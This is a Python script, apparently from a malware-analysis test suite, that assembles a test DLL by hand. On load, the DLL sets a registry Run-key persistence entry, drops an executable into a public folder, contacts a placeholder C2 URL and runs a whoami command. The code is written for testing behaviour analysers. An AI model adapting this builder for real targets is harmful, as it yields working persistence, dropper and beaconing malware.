"""행위 분석 테스트용 DLL 생성기.

DllMain이 다음을 차례로 하는 x86 코드를 손으로 조립한다. 대상은 모두 테스트용 이름이고,
에뮬레이터 안에서만 실행한다 (실제 실행 금지 — 레지스트리 Run 키와 파일을 만든다).

1. CreateMutexA("Global\\PEA_TestMutex")
2. IsDebuggerPresent()
3. RegCreateKeyExA(HKCU\\...\\CurrentVersion\\Run) + RegSetValueExA("PEA_Updater" = C:\\Users\\Public\\pea_upd.exe)
4. CreateFileA(C:\\Users\\Public\\pea_upd.exe) + WriteFile(작은 PE) + CloseHandle
5. InternetOpenA(UA) + InternetOpenUrlA("http://c2.pea-test.invalid/gate.php?id=7")
6. WinExec("cmd.exe /c whoami > C:\\Users\\Public\\pea_who.txt")
"""
from __future__ import annotations

import struct

from sample_builder import build_pe32

MUTEX = "Global\\PEA_TestMutex"
RUN_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
VALUE_NAME = "PEA_Updater"
DROP_PATH = "C:\\Users\\Public\\pea_upd.exe"
USER_AGENT = "Mozilla/5.0 (PEA-Test)"
URL = "http://c2.pea-test.invalid/gate.php?id=7"
COMMAND = "cmd.exe /c whoami > C:\\Users\\Public\\pea_who.txt"

IMPORTS = {
    "kernel32.dll": ["CreateMutexA", "IsDebuggerPresent", "CreateFileA", "WriteFile", "CloseHandle", "WinExec"],
    "advapi32.dll": ["RegCreateKeyExA", "RegSetValueExA"],
    "wininet.dll": ["InternetOpenA", "InternetOpenUrlA"],
}


def _inner_pe() -> bytes:
    return build_pe32({"kernel32.dll": ["ExitProcess"]}, ["dropped payload"])


def build() -> bytes:
    dropped = _inner_pe()
    # .data 배치: [문자열들][변수 4개][드롭할 PE]
    strings = [MUTEX, RUN_KEY, VALUE_NAME, DROP_PATH, USER_AGENT, URL, COMMAND]
    blob = b""
    offs = {}
    for s in strings:
        offs[s] = len(blob)
        blob += s.encode() + b"\x00"
    while len(blob) % 4:
        blob += b"\x00"
    var = len(blob)  # hkey, hfile, written, hinet
    blob += bytes(16)
    payload_off = len(blob)
    blob += dropped

    def code(layout):
        base = layout["data"]
        iat = layout["iat"]
        va = lambda s: base + offs[s]  # noqa: E731
        hkey, hfile, written, hinet = (base + var + 4 * i for i in range(4))
        c = bytearray()

        def push(v):
            c.extend(b"\x68" + struct.pack("<I", v & 0xFFFFFFFF))

        def push_mem(addr):
            c.extend(b"\xFF\x35" + struct.pack("<I", addr))  # push dword [addr]

        def call(fn, *args, store=None):
            for a in reversed(args):
                if isinstance(a, tuple):  # ("mem", addr)
                    push_mem(a[1])
                else:
                    push(a)
            c.extend(b"\xFF\x15" + struct.pack("<I", iat[fn]))
            if store is not None:
                c.extend(b"\xA3" + struct.pack("<I", store))  # mov [store], eax

        call("CreateMutexA", 0, 0, va(MUTEX))
        call("IsDebuggerPresent")
        call("RegCreateKeyExA", 0x80000001, va(RUN_KEY), 0, 0, 0, 0xF003F, 0, hkey, 0)
        call("RegSetValueExA", ("mem", hkey), va(VALUE_NAME), 0, 1, va(DROP_PATH), len(DROP_PATH) + 1)
        call("CreateFileA", va(DROP_PATH), 0x40000000, 0, 0, 2, 0x80, 0, store=hfile)
        call("WriteFile", ("mem", hfile), base + payload_off, len(dropped), written, 0)
        call("CloseHandle", ("mem", hfile))
        call("InternetOpenA", va(USER_AGENT), 0, 0, 0, 0, store=hinet)
        call("InternetOpenUrlA", ("mem", hinet), va(URL), 0, 0, 0, 0)
        call("WinExec", va(COMMAND), 0)
        c.extend(b"\xB8\x01\x00\x00\x00\xC2\x0C\x00")  # mov eax, 1 / ret 12
        return bytes(c)

    return build_pe32(IMPORTS, data_section=blob, is_dll=True, code=code)
